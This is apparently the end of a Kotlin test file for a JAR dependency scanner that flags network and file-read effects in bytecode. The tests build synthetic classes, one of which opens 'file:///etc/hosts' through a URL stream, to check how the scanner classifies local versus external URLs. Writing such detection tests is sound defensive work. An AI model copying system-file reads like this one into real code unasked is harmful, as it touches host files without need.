        writeJar(ifneUnsafeJar, mapOf("com/acme/IfneUnsafe.class" to ifneFallthroughBytes))
        assertTrue(
            JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in DependencyXrayScanner
            .scanJar(ifneUnsafeJar)
            .artifacts
            .single()
            .effects,
        )
    }

    @Test
    fun `covers local file url ctor and standalone classifier verdicts`() {
        val urlDesc = ClassDesc.ofInternalName("java/net/URL")
        val localFileUrlBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/LocalFileUrl")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody("readLocal", ConstantDescs.MTD_void, ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC) { code ->
                    code
                        .new_(urlDesc)
                        .dup()
                        .ldc(code.constantPool().stringEntry("file:///etc/hosts"))
                        .invokespecial(urlDesc, "<init>", MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)V"))
                        .invokevirtual(urlDesc, "openStream", MethodTypeDesc.ofDescriptor("()Ljava/io/InputStream;"))
                        .pop()
                        .return_()
                }
            }
        val localJar = tempDir.resolve("local-file-url.jar")
        writeJar(localJar, mapOf("com/acme/LocalFileUrl.class" to localFileUrlBytes))
        val localArt = DependencyXrayScanner.scanJar(localJar).artifacts.single()
        assertFalse(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in localArt.effects)
        assertFalse(XrayGuaranteeGapCode.ISOLATED_PER_JAR_ANALYSIS in localArt.guaranteeGapCodes)

        val extBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/DupGuard")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody("check", MethodTypeDesc.ofDescriptor("(Ljava/net/URL;)V"), ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC) { code ->
                    code
                        .aload(0)
                        .invokevirtual(urlDesc, "openStream", MethodTypeDesc.ofDescriptor("()Ljava/io/InputStream;"))
                        .pop()
                        .return_()
                }
            }
        val extJar = tempDir.resolve("ext-url.jar")
        writeJar(extJar, mapOf("com/acme/DupGuard.class" to extBytes))

        val localUniverse = FatJarUniverse.open(localJar)
        val extUniverse = FatJarUniverse.open(extJar)
        val rawFx = setOf(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP, JvmEffect.JVM_EFFECT_FS_READ)
        val sinkCallee = MethodSignature("java/net/URL", "openStream", "()Ljava/io/InputStream;")
        io.mazewall.sbob.core.internal.JdkRuntimeIndex
            .open(null)
            .use { jdk ->
                val localHierarchy =
                    io.mazewall.sbob.core.internal
                        .HierarchyIndex(localUniverse, jdk)
                val extHierarchy =
                    io.mazewall.sbob.core.internal
                        .HierarchyIndex(extUniverse, jdk)
                val localRes =
                    io.mazewall.sbob.core.internal.XrayUrlSinkClassifier
                        .filterXrayEffects(MethodSignature("com/acme/LocalFileUrl", "readLocal", "()V"), sinkCallee, rawFx, localHierarchy)
                assertEquals(
                    io.mazewall.sbob.core.internal.XrayUrlSinkClassifier.UrlSinkVerdict.SUPPRESS_PROVABLY_LOCAL,
                    localRes.verdict,
                )
                val condyRes =
                    io.mazewall.sbob.core.internal.XrayUrlSinkClassifier
                        .filterXrayEffects(
                            MethodSignature("com/acme/LocalFileUrl", "readLocal", "()V"),
                            sinkCallee,
                            rawFx,
                            localHierarchy,
                            isCondy = true,
                        )
                assertEquals(
                    io.mazewall.sbob.core.internal.XrayUrlSinkClassifier.UrlSinkVerdict.SUPPRESS_EXTERNAL_URL_PARAM,
                    condyRes.verdict,
                )
                val extRes =
                    io.mazewall.sbob.core.internal.XrayUrlSinkClassifier
                        .filterXrayEffects(MethodSignature("com/acme/DupGuard", "check", "(Ljava/net/URL;)V"), sinkCallee, rawFx, extHierarchy)
                assertEquals(
                    io.mazewall.sbob.core.internal.XrayUrlSinkClassifier.UrlSinkVerdict.SUPPRESS_EXTERNAL_URL_PARAM,
                    extRes.verdict,
                )
            }
    }

    private fun writeJar(
        dest: Path,
        entries: Map<String, ByteArray>,
    ) {
        val out = ByteArrayOutputStream()
        ZipOutputStream(out).use { zos ->
            for ((name, data) in entries.toSortedMap()) {
                zos.putNextEntry(ZipEntry(name))
                zos.write(data)
                zos.closeEntry()
            }
        }
        Files.write(dest, out.toByteArray())
    }
}
